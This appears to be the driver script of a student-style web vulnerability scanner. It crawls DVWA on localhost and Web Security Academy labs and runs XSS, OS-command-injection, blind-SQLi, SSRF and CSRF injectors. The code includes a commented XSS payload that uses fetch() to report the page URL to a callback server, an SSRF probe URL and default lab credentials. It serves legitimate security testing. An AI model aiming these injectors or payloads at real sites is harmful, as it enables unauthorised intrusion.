from selenium.common.exceptions import InvalidArgumentException, SessionNotCreatedException
import crawler.selenium_crawler as selenium_crawler
from Scanner.valunerabilitys.injector import *
from Scanner.valunerabilitys.RequestScanner import *
from Scanner.crawler.RequestCollector import *
from threading import Thread
from payloads import *

# "http://localhost/pocServer/"
# "http://localhost/DVWA-master/vulnerabilities/sqli/"
# http://web.simmons.edu/~grovesd/comm244/notes/week2/links

MAX_PAYLOADS = 10


def scan_injectors(injectors):
    threads = []
    for injector in injectors:
        t = Thread(target=injector.scan)
        t.start()
        threads.append(t)
        time.sleep(2)

    for thread in threads:
        thread.join()


def main():
    try:
        max_links = 40
        max_depth = 6

        """# address = "https://www.gov.il/"
        # example_crawler = selenium_crawler.Crawler(address, include_subdomains=True)
        # print(example_crawler.crawl(max_links, max_depth))
        # address = "https://0a4000920320c88c848d36a100c1002b.web-security-academy.net/login"
        # username = 'wiener'
        # password = 'peter'
        address = "http://localhost/SSRF/Ssrf_demo.php"
        username = 'admin'
        password = 'password'
        cookies_and_login_url = crawler.login(address, username, password)
        print(cookies_and_login_url)
        cookies = cookies_and_login_url[0]
        session = requests.session()
        if cookies:
            requests_cookies = {cookie['name']: cookie['value'] for cookie in cookies}
            print(requests_cookies)
            session.cookies.update(requests_cookies)

        # url after user is logged in
        logged_in_url = cookies_and_login_url[-1]
        session.get(logged_in_url)
        crawler.web_crawler(logged_in_url, username, password, session, cookies)
        requests_dict = crawler.requests_dict
        for k, v in requests_dict.items():
            print(k)
            for r in v:
                print(r)

        scanner = Ssrf(requests_dict, session, None, payload="http://localhost/server/counter.php?vul=SsrfRequestBased%26url=XXXXX")
        success_attempts = scanner.check_vulnerability()
        print(success_attempts)
        for item in success_attempts:
            print(item[0])"""

        address = "http://localhost/dvwa-master/"  # "http://localhost/SSRF/Ssrf_demo.php"  # "http://localhost/DVWA-master"
        username = 'admin'
        password = 'password'
        # print(selenium_crawler.Crawler.extract_subdomains(address))
        # print(selenium_crawler.Crawler.get_main_domain(address))
        # address = "http://210.123.207.17/"""""
        selenium_crawler_instance = selenium_crawler.Crawler(address, ['php'])
        # selenium_crawler_instance.login(username, password)

        site_map = ['http://localhost/DVWA-master', 'http://localhost/DVWA-master/',
                    'http://localhost/DVWA-master/instructions.php', 'http://localhost/DVWA-master/setup.php',
                    'http://localhost/DVWA-master/vulnerabilities/brute/',
                    'http://localhost/DVWA-master/vulnerabilities/exec/',
                    'http://localhost/DVWA-master/vulnerabilities/csrf/',
                    'http://localhost/DVWA-master/vulnerabilities/fi/?page=include.php',
                    'http://localhost/DVWA-master/vulnerabilities/upload/',
                    'http://localhost/DVWA-master/vulnerabilities/captcha/',
                    'http://localhost/DVWA-master/vulnerabilities/sqli/',
                    'http://localhost/DVWA-master/vulnerabilities/sqli_blind/',
                    'http://localhost/DVWA-master/vulnerabilities/weak_id/',
                    'http://localhost/DVWA-master/vulnerabilities/xss_d/',
                    'http://localhost/DVWA-master/vulnerabilities/xss_r/',
                    'http://localhost/DVWA-master/vulnerabilities/xss_s/',
                    'http://localhost/DVWA-master/vulnerabilities/csp/',
                    'http://localhost/DVWA-master/vulnerabilities/javascript/',
                    'http://localhost/DVWA-master/vulnerabilities/open_redirect/',
                    'http://localhost/DVWA-master/security.php', 'http://localhost/DVWA-master/phpinfo.php',
                    'http://localhost/DVWA-master/about.php', 'http://localhost/DVWA-master/logout.php']
        # site_map = ['http://localhost/DVWA-master/vulnerabilities/xss_r/']
        #            'http://localhost/DVWA-master/vulnerabilities/xss_r/']
        # site_map = ['https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/', 'https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/post?postId=3', 'https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/post?postId=6', 'https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/post?postId=9', 'https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/post?postId=2', 'https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/post?postId=8', 'https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/post?postId=1', 'https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/post?postId=7', 'https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/post?postId=5', 'https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/post?postId=10', 'https://0a36009d03c3627f80e794b500c10030.web-security-academy.net/post?postId=4']
        # site_map = selenium_crawler_instance.crawl()
        print(site_map)
        """
        collector = RequestCollector(site_map, driver=selenium_crawler_instance.driver)
        requests_dict = collector.collect_requests()

        session = requests.session()
        scanner = Csrf(requests_dict, session, None)
        success_attempts = scanner.check_vulnerability()
        print("csrf found ----> ", success_attempts)
        """

        selenium_crawler_instance.driver.refresh()
        # injector = Xss(site_map, '<script>alert(2)</script>', selenium_crawler_instance, 'script', 'alert(2)')
        # injector.scan()

        # injector = XssGetRequestBased(site_map,
        #                              "<script>fetch('http://localhost/server/counter.php?vul=XssRequestBased&url=' + window.location.href);</script>",
        #                              selenium_crawler_instance)
        # injector.scan()

        # injector = XssAlertBased(site_map, '<script>alert(1)</script>', selenium_crawler_instance)
        # injector.scan()

        # injector = BlindSqli(site_map, BLIND_SQLI_BASED_PAYLOADS, selenium_crawler_instance, 5)
        # injector.scan()

        # injector = Xss(site_map, XSS_PAYLOADS, selenium_crawler_instance, 'script', 'alert')
        # injector.scan()

        with open('osi-succes-string.txt', 'r') as file:
            content = file.read()

        # Osi(site_map, OSI_PAYLOADS, selenium_crawler_instance, content)
        scan_injectors([XssGetRequestBased(site_map,
                                           XSS_GET_REQUEST_BASED_PAYLOADS[:3:],
                                           selenium_crawler_instance),
                        Osi(site_map, OSI_PAYLOADS[:3:], selenium_crawler_instance, content)])

        injector = XssAlertBased(site_map, XSS_PAYLOADS, selenium_crawler_instance, 'script', 'alert')
        injector.scan()

        injector = BlindSqli(site_map, BLIND_SQLI_BASED_PAYLOADS[:3:], selenium_crawler_instance, 5)
        injector.scan()

        print('XSS REQUEST BASED AND OSI FINISHED!')


    except SessionNotCreatedException as e:
        print(f"WebDriver setup error: Session creation: {e}")  # dont press logout
    except InvalidArgumentException as e:
        print(f"WebDriver setup error: Invalid argument:  {e}")
    except InvalidTime as e:
        print(e.what())


if __name__ == "__main__":
    main()
